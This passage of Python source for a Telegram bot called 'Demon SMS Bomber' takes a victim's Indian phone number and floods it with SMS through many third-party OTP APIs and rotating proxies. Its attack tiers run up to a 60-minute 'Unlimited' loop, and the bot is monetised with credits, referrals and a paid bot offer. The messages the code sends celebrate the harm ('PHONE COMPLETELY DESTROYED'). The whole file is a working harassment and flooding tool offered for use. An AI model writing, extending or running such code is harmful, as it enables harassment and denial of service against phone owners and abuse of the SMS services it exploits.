    kb = types.ReplyKeyboardMarkup(resize_keyboard=True, row_width=2)
    kb.row("📊 𝐁𝐨𝐭 𝐒𝐭𝐚𝐭𝐬",   "👤 𝐔𝐬𝐞𝐫 𝐈𝐧𝐟𝐨")
    kb.row("💰 𝐀𝐝𝐝 𝐂𝐫𝐞𝐝𝐢𝐭𝐬", "🎁 𝐁𝐮𝐥𝐤 𝐂𝐫𝐞𝐝𝐢𝐭𝐬")
    kb.row("⛔ 𝐁𝐚𝐧 𝐔𝐬𝐞𝐫",    "✅ 𝐔𝐧𝐛𝐚𝐧 𝐔𝐬𝐞𝐫")
    kb.row("📢 𝐁𝐫𝐨𝐚𝐝𝐜𝐚𝐬𝐭",  "➕ 𝐀𝐝𝐝 𝐀𝐝𝐦𝐢𝐧")
    kb.row("🔙 𝐌𝐚𝐢𝐧 𝐌𝐞𝐧𝐮")
    return kb

def tier_inline_keyboard():
    kb = InlineKeyboardMarkup(row_width=2)
    kb.add(
        InlineKeyboardButton("💣 Normal (100 SMS)", callback_data="tier_normal"),
        InlineKeyboardButton("⚡ Premium (200 SMS)", callback_data="tier_premium"),
        InlineKeyboardButton(f"☢️ Nuclear ({len(INDIA_SMS_APIS)} SMS)", callback_data="tier_nuclear"),
        InlineKeyboardButton("❌ Cancel", callback_data="tier_cancel")
    )
    return kb

# ─── /start COMMAND ──────────────────────────────────────────────

@bot.message_handler(commands=['start'])
def start_command(message):
    uid     = str(message.from_user.id)
    uid_int = message.from_user.id

    if is_banned(uid_int):
        bot.send_message(message.chat.id, add_footer(
            "🚫 <b>ACCESS DENIED — BANNED</b>\n"
            f"Contact {DEVELOPER_USERNAME} to appeal."
        ))
        return

    args = message.text.split()

    if len(args) > 1 and args[1].startswith("short_"):
        sid = args[1][6:]
        if sid in shortener_links and not shortener_links[sid]["completed"]:
            shortener_links[sid]["completed"] = True
            save_db("shortener_links", shortener_links)
            add_credits(uid, 200)
            bot.send_message(message.chat.id, add_footer(
                "🎉 <b>SHORTENER DONE!</b>\n"
                "🎁 Reward: <code>200 Credits (20 Bombs)</code>\n"
                f"💰 Balance: <code>{get_user_credits(uid)}</code>"
            ))

    ref_source = None
    if len(args) > 1 and not args[1].startswith("short_"):
        ref_source = args[1]

    not_joined = check_channel_join(uid_int)
    if not_joined:
        kb = InlineKeyboardMarkup()
        for ch in MUST_JOIN_CHANNELS:
            kb.add(InlineKeyboardButton(text=f"{ch['icon']} {ch['name']}", url=ch["url"]))
        kb.add(InlineKeyboardButton(text="✅ I Joined — Verify", callback_data="verify_join"))
        bot.send_message(message.chat.id, add_footer(
            "🔐 <b>JOIN ALL CHANNELS FIRST</b>\n"
            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            "📢 Main Channel\n👥 Group\n🔐 Backup\n📺 YouTube\n\n"
            "After joining press ✅ Verify below."
        ), reply_markup=kb, disable_web_page_preview=True)
        return

    is_new = uid not in users
    if is_new:
        users[uid] = {
            "username":    message.from_user.username or "N/A",
            "first_name":  message.from_user.first_name or "User",
            "joined":      time.time(),
            "last_seen":   time.time(),
            "total_bombs": 0,
            "total_sms":   0,
        }
        if not is_owner(uid_int):
            credits[uid] = 50
        referrals[uid] = 0
        save_db("users", users); save_db("credits", credits); save_db("referrals", referrals)

        if ref_source and ref_source in users and ref_source != uid:
            referred_by[uid]       = ref_source
            referrals[ref_source]  = referrals.get(ref_source, 0) + 1
            add_credits(ref_source, 5)
            save_db("referred_by", referred_by); save_db("referrals", referrals)
            try:
                bot.send_message(int(ref_source), add_footer(
                    f"🎉 <b>{message.from_user.first_name}</b> joined via your link!\n"
                    f"💰 +5 credits  |  Total refs: <code>{referrals[ref_source]}</code>\n"
                    f"💡 2 refs = 10 credits = 10 min Unlimited!"
                ))
            except Exception: pass

    users[uid]["last_seen"] = time.time()
    save_db("users", users)

    uc  = get_user_credits(uid)
    ur  = referrals.get(uid, 0)
    rl  = f"https://t.me/{BOT_USERNAME}?start={uid}"
    cd  = "♾️ Unlimited" if is_owner(uid_int) else str(uc)
    bd  = "♾️ Unlimited" if is_owner(uid_int) else str(uc // 10)
    badge = ("👑 <b>OWNER — UNLIMITED ACCESS</b>" if is_owner(uid_int) else
             "🛡️ <b>ADMIN ACCESS</b>" if is_admin(uid_int) else "✅ <b>ACCESS GRANTED</b>")
    bonus = "\n🎊 <b>Welcome bonus: 50 Credits (5 Bombs)!</b>" if is_new and not is_owner(uid_int) else ""

    bot.send_message(message.chat.id, add_footer(
        "⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡\n"
        "<b>💥 𝐃𝐄𝐌𝐎𝐍 𝐒𝐌𝐒 𝐁𝐎𝐌𝐁𝐄𝐑 💥</b>\n"
        "⚡⚡⚡⚡⚡⚡⚡⚡⚡⚡\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"👋 <b>Welcome, {message.from_user.first_name}!</b>\n"
        f"{badge}{bonus}\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"💰 <b>Credits:</b>  <code>{cd}</code>\n"
        f"💣 <b>Bombs:</b>    <code>{bd}</code>\n"
        f"👥 <b>Referrals:</b><code>{ur}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "🔗 <b>Your Referral Link:</b>\n"
        f"<code>{rl}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "<code>2 Refer  ➜  10 Credits (= 10 min Unlimited)</code>\n"
        "<code>20 Refer ➜  API Access</code>\n"
        "<code>50 Refer ➜  Free Bot  </code>"
    ), reply_markup=main_menu_keyboard(uid_int), disable_web_page_preview=True)

@bot.callback_query_handler(func=lambda c: c.data == "verify_join")
def verify_join_callback(call):
    if check_channel_join(call.from_user.id):
        bot.answer_callback_query(call.id, "❌ Join ALL channels first!", show_alert=True)
    else:
        bot.answer_callback_query(call.id, "✅ Verified!")
        try: bot.delete_message(call.message.chat.id, call.message.message_id)
        except Exception: pass
        start_command(call.message)

# ─── 🇮🇳 INDIA SMS BOMBER ─────────────────────────────────────────

@bot.message_handler(func=lambda m: m.text == "🇮🇳 𝐈𝐧𝐝𝐢𝐚 𝐒𝐌𝐒 𝐁𝐨𝐦𝐛𝐞𝐫")
def india_sms_handler(message):
    uid     = str(message.from_user.id)
    uid_int = message.from_user.id
    if is_banned(uid_int): return

    if not is_owner(uid_int):
        if uid in attack_logs and "last_attack" in attack_logs[uid]:
            rem = 60 - int(time.time() - attack_logs[uid]["last_attack"])
            if rem > 0:
                prog = int((60-rem)/3)
                bot.send_message(message.chat.id, add_footer(
                    "⏳ <b>COOLDOWN ACTIVE</b>\n"
                    f"⏱ Wait: <code>{rem}s</code>\n"
                    f"[<code>{'█'*prog+'░'*(20-prog)}</code>]"
                ))
                return

    if get_user_credits(uid) < 10:
        bot.send_message(message.chat.id, add_footer(
            "❌ <b>NOT ENOUGH CREDITS</b>\n"
            f"Have: <code>{get_user_credits(uid)}</code>  Need: <code>10</code>\n"
            "🎁 Earn via 2 referrals or shortener!"
        ))
        return

    attack_logs[uid] = {"country": "india_sms"}
    save_db("attack_logs", attack_logs)

    bot.send_message(message.chat.id, add_footer(
        "🇮🇳 <b>INDIA SMS BOMBER</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"📡 <b>APIs:</b> <code>{len(INDIA_SMS_APIS)}</code>  "
        f"🌐 <b>Proxies:</b> <code>{len(PROXY_LIST)}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "💣 Normal:   <code>100 SMS  — 10 credits</code>\n"
        "⚡ Premium:  <code>200 SMS  — 10 credits</code>\n"
        f"☢️ Nuclear:  <code>{len(INDIA_SMS_APIS)} SMS  — 10 credits</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "⬇️ Select attack tier:"
    ), reply_markup=tier_inline_keyboard())

@bot.callback_query_handler(func=lambda c: c.data and c.data.startswith("tier_"))
def tier_callback(call):
    uid = str(call.from_user.id)
    data = call.data
    if data == "tier_cancel":
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.answer_callback_query(call.id, "❌ Cancelled")
        bot.edit_message_text(add_footer("❌ <b>Cancelled.</b>"), call.message.chat.id, call.message.message_id,
                              reply_markup=None)
        return

    if uid not in attack_logs:
        bot.answer_callback_query(call.id, "⚠️ Session expired. Try again.", show_alert=True)
        return

    tier_map = {"tier_normal": "normal", "tier_premium": "premium", "tier_nuclear": "nuclear"}
    attack_logs[uid]["tier"] = tier_map.get(data, "normal")
    save_db("attack_logs", attack_logs)

    bot.answer_callback_query(call.id, f"✅ {data.split('_')[1].upper()} tier selected")
    bot.edit_message_text(add_footer(
        "📱 <b>Enter Indian Mobile Number</b>\n"
        "Format: <b>10 digits</b> → <code>9876543210</code>"
    ), call.message.chat.id, call.message.message_id, reply_markup=None)

    msg = bot.send_message(call.message.chat.id, add_footer(
        "📱 <b>Enter Indian Mobile Number</b>\n"
        "Format: <b>10 digits</b> → <code>9876543210</code>"
    ))
    bot.register_next_step_handler(msg, process_phone_number)

def process_phone_number(message):
    uid = str(message.from_user.id)
    if message.text and message.text.startswith('/'): return
    if uid not in attack_logs or "tier" not in attack_logs.get(uid, {}):
        bot.send_message(message.chat.id, add_footer("⚠️ Session expired."),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    phone = ''.join(filter(str.isdigit, message.text or ""))
    if len(phone) != 10:
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer(
            "❌ <b>Invalid!</b> Exactly 10 digits needed.\nExample: <code>9876543210</code>"
        ), reply_markup=main_menu_keyboard(message.from_user.id))
        return

    attack_logs[uid]["phone"]   = phone
    attack_logs[uid]["display"] = "+91 " + phone
    save_db("attack_logs", attack_logs)

    tier = attack_logs[uid].get("tier", "normal")
    cnt  = 200 if tier == "premium" else len(INDIA_SMS_APIS) if tier == "nuclear" else 100
    icon = {"normal": "💣", "premium": "⚡", "nuclear": "☢️"}.get(tier, "💣")

    msg = bot.send_message(message.chat.id, add_footer(
        "⚠️ <b>CONFIRM ATTACK</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🎯 Target: <code>+91 {phone}</code>\n"
        f"{icon} Tier:   <code>{tier.upper()}</code>\n"
        f"📨 SMS:    <code>{cnt}</code>\n"
        f"💰 Cost:   <code>10 credits</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "Reply <code>CONFIRM</code> to launch 🚀\n"
        "Reply <code>CANCEL</code> to abort ❌"
    ))
    bot.register_next_step_handler(msg, handle_attack_confirmation)

def handle_attack_confirmation(message):
    uid = str(message.from_user.id)
    if not message.text or message.text.upper() != "CONFIRM":
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer("❌ <b>Aborted.</b>"),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return
    if uid not in attack_logs:
        bot.send_message(message.chat.id, add_footer("⚠️ Session expired!"),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return
    if not deduct_credit(message.from_user.id, 10):
        bot.send_message(message.chat.id, add_footer(
            f"❌ Not enough credits! Have: <code>{get_user_credits(uid)}</code>"
        ), reply_markup=main_menu_keyboard(message.from_user.id))
        return

    attack_logs[uid]["last_attack"] = time.time()
    tier    = attack_logs[uid].get("tier", "normal")
    phone   = attack_logs[uid]["phone"]
    display = attack_logs[uid]["display"]
    save_db("attack_logs", attack_logs)

    lm = bot.send_message(message.chat.id, add_footer(
        "⚡ <b>INITIALIZING ATTACK...</b>\n"
        "🔧 Loading APIs...\n🌐 Rotating proxies...\n🎯 Locking target..."
    ), reply_markup=main_menu_keyboard(message.from_user.id))

    threading.Thread(
        target=execute_attack,
        args=(uid, message.chat.id, tier, phone, display, lm.message_id),
        daemon=True
    ).start()

def execute_attack(uid, chat_id, tier, phone, display, msg_id):
    if   tier == "premium": pool = random.sample(INDIA_SMS_APIS, min(200, len(INDIA_SMS_APIS)))
    elif tier == "nuclear": pool = INDIA_SMS_APIS[:]
    else:                   pool = random.sample(INDIA_SMS_APIS, min(100, len(INDIA_SMS_APIS)))
    random.shuffle(pool)
    total  = len(pool)
    ok = bad = 0
    t0     = time.time()
    FRAMES = ["💥","⚡","🔥","💢","💫","☢️","🌪️","⚠️","🎯","💣"]

    for i, api in enumerate(pool):
        if call_api_safe(api, phone): ok += 1
        else: bad += 1
        if (i+1) % 8 == 0 or i+1 == total:
            pct   = (i+1)/total*100
            bar   = "█"*int(pct/5) + "░"*(20-int(pct/5))
            frame = FRAMES[(i//8) % len(FRAMES)]
            rate  = ok/(i+1)*100
            spd   = (i+1)/max(time.time()-t0, 0.01)
            dmtr  = ("🔴🔴🔴🔴🔴 DESTROYED" if ok>=80 else
                     "🟠🟠🟠🟠⚪ CRITICAL"  if ok>=50 else
                     "🟡🟡🟡⚪⚪ HEAVY"     if ok>=30 else
                     "🟢🟢⚪⚪⚪ MODERATE"  if ok>=10 else
                     "⚪⚪⚪⚪⚪ STARTING")
            try:
                bot.edit_message_text(
                    chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
                    text=add_footer(
                        f"{frame} <b>BOMBING IN PROGRESS...</b>\n"
                        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"🎯 Target: <code>{display}</code>\n"
                        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"📊 <code>{i+1}/{total}</code>  [{bar}]  <code>{pct:.0f}%</code>\n"
                        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"✅ Hit:   <code>{ok}</code>\n"
                        f"❌ Miss:  <code>{bad}</code>\n"
                        f"📈 Rate:  <code>{rate:.1f}%</code>\n"
                        f"⚡ Speed: <code>{spd:.1f} req/s</code>\n"
                        f"🌐 Proxy: <code>rotating ({len(PROXY_LIST)} total)</code>\n"
                        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                        f"💀 Damage: <code>{dmtr}</code>"
                    )
                )
            except Exception:
                pass
            time.sleep(0.3)

    elapsed = time.time() - t0
    fr      = ok/total*100 if total > 0 else 0
    verdict = ("☠️ PHONE COMPLETELY DESTROYED!" if fr>=80 else
               "🔥 CRITICAL DAMAGE DONE!"       if fr>=60 else
               "⚡ HEAVY BOMBING COMPLETE!"      if fr>=40 else
               "💥 ATTACK COMPLETE!")
    stars   = "⭐" * min(5, max(1, int(fr/20)))

    try:
        bot.edit_message_text(
            chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
            text=add_footer(
                "🏆 <b>ATTACK REPORT</b>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"🎯 Target:       <code>{display}</code>\n"
                f"🔥 Tier:         <code>{tier.upper()}</code>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"📨 Total Fired:  <code>{total}</code>\n"
                f"✅ Successful:   <code>{ok}</code>\n"
                f"❌ Failed:       <code>{bad}</code>\n"
                f"📈 Success Rate: <code>{fr:.1f}%</code>\n"
                f"⏱ Duration:     <code>{elapsed:.1f}s</code>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"Rating: {stars}\n<b>{verdict}</b>"
            )
        )
    except Exception:
        pass

    try:
        users[str(uid)]["total_bombs"] = users[str(uid)].get("total_bombs", 0) + 1
        users[str(uid)]["total_sms"]   = users[str(uid)].get("total_sms",   0) + total
        save_db("users", users)
    except Exception:
        pass

# ─── 🔥 UNLIMITED BOMB ────────────────────────────────────────────

@bot.message_handler(func=lambda m: m.text == "🔥 𝐔𝐧𝐥𝐢𝐦𝐢𝐭𝐞𝐝 𝐁𝐨𝐦𝐛")
def unlimited_bomb_handler(message):
    uid     = str(message.from_user.id)
    uid_int = message.from_user.id
    if is_banned(uid_int): return

    if not is_owner(uid_int):
        if uid in attack_logs and "last_attack" in attack_logs[uid]:
            rem = 60 - int(time.time() - attack_logs[uid]["last_attack"])
            if rem > 0:
                prog = int((60-rem)/3)
                bot.send_message(message.chat.id, add_footer(
                    "⏳ <b>COOLDOWN ACTIVE</b>\n"
                    f"⏱ Wait: <code>{rem}s</code>\n"
                    f"[<code>{'█'*prog+'░'*(20-prog)}</code>]"
                ))
                return

    uc = get_user_credits(uid)
    if uc < 10 and not is_owner(uid_int):
        bot.send_message(message.chat.id, add_footer(
            "❌ <b>NOT ENOUGH CREDITS</b>\n"
            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"💰 You have: <code>{uc} credits</code>\n"
            "💡 <b>10 credits = 10 minutes bombing</b>\n"
            "🎁 Get credits by referring 2 friends!"
        ))
        return

    attack_logs[uid] = {"mode": "unlimited"}
    save_db("attack_logs", attack_logs)

    credit_note = "♾️ <b>Owner:</b> FREE" if is_owner(uid_int) else f"💰 You have: <code>{uc} credits</code>"

    msg = bot.send_message(message.chat.id, add_footer(
        "🔥 <b>UNLIMITED BOMB</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"📡 APIs: <code>{len(INDIA_SMS_APIS)}</code>  "
        f"🌐 Proxies: <code>{len(PROXY_LIST)}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "<b>💰 Cost:</b>\n"
        "<code>10 min  = 10 credits  (2 refs)</code>\n"
        "<code>20 min  = 20 credits  (4 refs)</code>\n"
        "<code>30 min  = 30 credits  (6 refs)</code>\n"
        "<code>60 min  = 60 credits  (12 refs)</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"{credit_note}\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "⏱ <b>Enter duration in minutes (10–60):</b>"
    ), reply_markup=types.ReplyKeyboardRemove())
    bot.register_next_step_handler(msg, process_unlimited_duration)

def process_unlimited_duration(message):
    uid = str(message.from_user.id)
    if message.text and message.text.startswith('/'): return
    if uid not in attack_logs or attack_logs[uid].get("mode") != "unlimited":
        bot.send_message(message.chat.id, add_footer("⚠️ Session expired. Try again."),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    try:
        minutes = int(message.text.strip())
    except (ValueError, TypeError):
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer("❌ Enter a number e.g. <code>10</code>"),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    if minutes < 10 or minutes > 60:
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer("❌ Duration must be <b>10–60 minutes</b>."),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    cost = (minutes // 10) * 10
    uc   = get_user_credits(uid)

    if uc < cost and not is_owner(message.from_user.id):
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer(
            "❌ <b>NOT ENOUGH CREDITS!</b>\n"
            f"Need: <code>{cost}</code>  Have: <code>{uc}</code>\n"
            f"💡 Refer {cost//5 - len(referrals.get(uid,[]))} more friends to get there!"
        ), reply_markup=main_menu_keyboard(message.from_user.id))
        return

    attack_logs[uid]["duration_min"] = minutes
    attack_logs[uid]["cost"]         = cost
    save_db("attack_logs", attack_logs)

    msg = bot.send_message(message.chat.id, add_footer(
        "📱 <b>Enter Indian Mobile Number</b>\n"
        "Format: <b>10 digits</b> → <code>9876543210</code>"
    ))
    bot.register_next_step_handler(msg, process_unlimited_phone)

def process_unlimited_phone(message):
    uid = str(message.from_user.id)
    if message.text and message.text.startswith('/'): return
    if uid not in attack_logs or "duration_min" not in attack_logs.get(uid, {}):
        bot.send_message(message.chat.id, add_footer("⚠️ Session expired."),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    phone = ''.join(filter(str.isdigit, message.text or ""))
    if len(phone) != 10:
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer(
            "❌ <b>Invalid!</b> Exactly 10 digits needed.\nExample: <code>9876543210</code>"
        ), reply_markup=main_menu_keyboard(message.from_user.id))
        return

    attack_logs[uid]["phone"]   = phone
    attack_logs[uid]["display"] = "+91 " + phone
    save_db("attack_logs", attack_logs)

    minutes = attack_logs[uid]["duration_min"]
    cost    = attack_logs[uid]["cost"]

    msg = bot.send_message(message.chat.id, add_footer(
        "⚠️ <b>UNLIMITED BOMB CONFIRMATION</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🎯 Target:   <code>+91 {phone}</code>\n"
        f"⏱ Duration: <code>{minutes} minutes</code>\n"
        f"📨 Mode:     <code>ALL {len(INDIA_SMS_APIS)} APIs LOOPING</code>\n"
        f"💰 Cost:     <code>{cost} credits</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "Reply <code>CONFIRM</code> to launch 🔥\n"
        "Reply <code>CANCEL</code> to abort ❌"
    ))
    bot.register_next_step_handler(msg, handle_unlimited_confirmation)

def handle_unlimited_confirmation(message):
    uid = str(message.from_user.id)
    if not message.text or message.text.upper() != "CONFIRM":
        attack_logs.pop(uid, None); save_db("attack_logs", attack_logs)
        bot.send_message(message.chat.id, add_footer("❌ <b>Aborted.</b>"),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return
    if uid not in attack_logs:
        bot.send_message(message.chat.id, add_footer("⚠️ Session expired!"),
                         reply_markup=main_menu_keyboard(message.from_user.id))
        return

    cost = attack_logs[uid].get("cost", 10)
    if not deduct_credit(message.from_user.id, cost):
        bot.send_message(message.chat.id, add_footer(
            f"❌ Not enough credits! Have: <code>{get_user_credits(uid)}</code>"
        ), reply_markup=main_menu_keyboard(message.from_user.id))
        return

    attack_logs[uid]["last_attack"] = time.time()
    phone   = attack_logs[uid]["phone"]
    display = attack_logs[uid]["display"]
    minutes = attack_logs[uid]["duration_min"]
    save_db("attack_logs", attack_logs)

    lm = bot.send_message(message.chat.id, add_footer(
        "🔥 <b>UNLIMITED BOMB LAUNCHING...</b>\n"
        "🔧 Loading APIs...\n🌐 Connecting proxies...\n🎯 Locking target..."
    ), reply_markup=main_menu_keyboard(message.from_user.id))

    threading.Thread(
        target=execute_unlimited_attack,
        args=(uid, message.chat.id, phone, display, minutes, lm.message_id),
        daemon=True
    ).start()

def execute_unlimited_attack(uid, chat_id, phone, display, minutes, msg_id):
    end_time  = time.time() + (minutes * 60)
    total_hit = 0
    total_mis = 0
    rounds    = 0
    t0        = time.time()
    FRAMES    = ["🔥","💥","⚡","☢️","💢","🌪️","💫","⚠️","🎯","💣"]
    last_edit = 0

    while time.time() < end_time:
        rounds += 1
        apis   = INDIA_SMS_APIS[:]
        random.shuffle(apis)

        for api in apis:
            if time.time() >= end_time:
                break
            if call_api_safe(api, phone): total_hit += 1
            else:                         total_mis += 1

            now = time.time()
            if now - last_edit >= 5:
                last_edit  = now
                elapsed    = int(now - t0)
                remaining  = max(0, int(end_time - now))
                total_done = total_hit + total_mis
                rate       = total_hit / max(total_done, 1) * 100
                spd        = total_done / max(elapsed, 1)
                frame      = FRAMES[(elapsed // 5) % len(FRAMES)]
                m_rem      = remaining // 60
                s_rem      = remaining % 60
                pct_done   = int((elapsed / (minutes * 60)) * 20)
                bar        = "█" * pct_done + "░" * (20 - pct_done)

                try:
                    bot.edit_message_text(
                        chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
                        text=add_footer(
                            f"{frame} <b>UNLIMITED BOMBING...</b>\n"
                            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"🎯 Target: <code>{display}</code>\n"
                            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"⏱ Remaining: <code>{m_rem}m {s_rem:02d}s</code>\n"
                            f"[<code>{bar}</code>]\n"
                            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"🔄 Rounds:  <code>{rounds}</code>\n"
                            f"✅ Hit:     <code>{total_hit}</code>\n"
                            f"❌ Miss:    <code>{total_mis}</code>\n"
                            f"📈 Rate:    <code>{rate:.1f}%</code>\n"
                            f"⚡ Speed:   <code>{spd:.1f} req/s</code>\n"
                            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                            f"💀 <b>Total SMS fired: <code>{total_hit + total_mis}</code></b>"
                        )
                    )
                except Exception:
                    pass

    elapsed  = time.time() - t0
    fr       = total_hit / max(total_hit + total_mis, 1) * 100
    verdict  = ("☠️ PHONE COMPLETELY OBLITERATED!" if fr >= 80 else
                "🔥 CRITICAL DESTRUCTION DONE!"   if fr >= 60 else
                "⚡ HEAVY DAMAGE INFLICTED!"        if fr >= 40 else
                "💥 UNLIMITED ATTACK COMPLETE!")
    stars    = "⭐" * min(5, max(1, int(fr / 20)))

    try:
        bot.edit_message_text(
            chat_id=chat_id, message_id=msg_id, parse_mode="HTML",
            text=add_footer(
                "🏆 <b>UNLIMITED BOMB REPORT</b>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"🎯 Target:      <code>{display}</code>\n"
                f"⏱ Duration:    <code>{minutes} minutes</code>\n"
                f"🔄 Rounds:      <code>{rounds}</code>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"💨 Total Fired: <code>{total_hit + total_mis}</code>\n"
                f"✅ Successful:  <code>{total_hit}</code>\n"
                f"❌ Failed:      <code>{total_mis}</code>\n"
                f"📈 Rate:        <code>{fr:.1f}%</code>\n"
                f"⏱ Time:        <code>{format_time(elapsed)}</code>\n"
                "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
                f"Rating: {stars}\n<b>{verdict}</b>"
            )
        )
    except Exception:
        pass

    try:
        users[str(uid)]["total_bombs"] = users[str(uid)].get("total_bombs", 0) + 1
        users[str(uid)]["total_sms"]   = users[str(uid)].get("total_sms",   0) + total_hit + total_mis
        save_db("users", users)
    except Exception:
        pass

# ─── INFO & UTILITY HANDLERS ──────────────────────────────────────

@bot.message_handler(func=lambda m: m.text == "📊 𝐁𝐨𝐦𝐛𝐞𝐫 𝐒𝐭𝐚𝐭𝐮𝐬")
def bomber_status_handler(message):
    bot.send_message(message.chat.id, add_footer(
        "📊 <b>SYSTEM STATUS</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "🟢 <b>All systems ONLINE</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        f"🇮🇳 India SMS: <code>{len(INDIA_SMS_APIS)} APIs</code>\n"
        f"🌐 Proxies:    <code>{len(PROXY_LIST)} loaded</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "<code>💣 Normal    → 100 SMS   (10 cr)</code>\n"
        "<code>⚡ Premium   → 200 SMS   (10 cr)</code>\n"
        f"<code>☢️ Nuclear   → {len(INDIA_SMS_APIS)} SMS   (10 cr)</code>\n"
        "<code>🔥 Unlimited → ∞ SMS/min (10 cr/10min)</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "⏱ Cooldown: <code>60s</code> between attacks\n"
        "💡 2 referrals = 10 credits = 10 min Unlimited!"
    ))

@bot.message_handler(func=lambda m: m.text == "🎁 𝐆𝐞𝐭 𝐅𝐫𝐞𝐞 𝐁𝐨𝐦𝐛𝐬")
def get_free_bombs_handler(message):
    sl = generate_shortener_link(str(message.from_user.id))
    bot.send_message(message.chat.id, add_footer(
        "🎁 <b>GET FREE CREDITS!</b>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "📌 <b>Method 1 — Shortener:</b>\n"
        "  Reward: <code>200 Credits (20 Bombs)</code>\n"
        f"  🔗 <code>{sl}</code>\n"
        "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
        "📌 <b>Method 2 — Referrals:</b>\n"
        "  <code>1 refer = 5 credits</code>\n"
        "  <code>2 refer = 10 credits = 10 min Unlimited!</code>"
    ), disable_web_page_preview=True)

@bot.message_handler(func=lambda m: m.text == "🤖 𝐎𝐰𝐧 𝐁𝐨𝐭")
def own_bot_handler(message):
    uid = str(message.from_user.id)
    ur  = referrals.get(uid, 0)
    rl  = f"https://t.me/{BOT_USERNAME}?start={uid}"
    if ur >= 50:
        bot.send_message(message.chat.id, add_footer(
            "🎊 <b>FREE BOT UNLOCKED!</b>\n"
            f"👥 Refs: <code>{ur}/50 ✅</code>\n"
            f"📞 Contact: {DEVELOPER_USERNAME}\n"
            f"🆔 Your ID: <code>{uid}</code>"
        ))
    else:
        pb = int(min(ur, 50) / 50 * 20)
        bot.send_message(message.chat.id, add_footer(
            "🤖 <b>GET YOUR OWN BOT</b>\n"
            "<code>━━━━━━━━━━━━━━━━━━━━━━━━━━━━━━</code>\n"
            f"Option 1 — <b>Referrals:</b> {ur}/50\n"
            f"[<code>{'█'*pb+'░'*(20-pb)}</code>]\n"
            f"Option 2 — <b>Buy $2:</b> {DEVELOPER_USERNAME}\n"
            f"🔗 <b>Your Link:</b>\n<code>{rl}</code>"
        ), disable_web_page_preview=True)

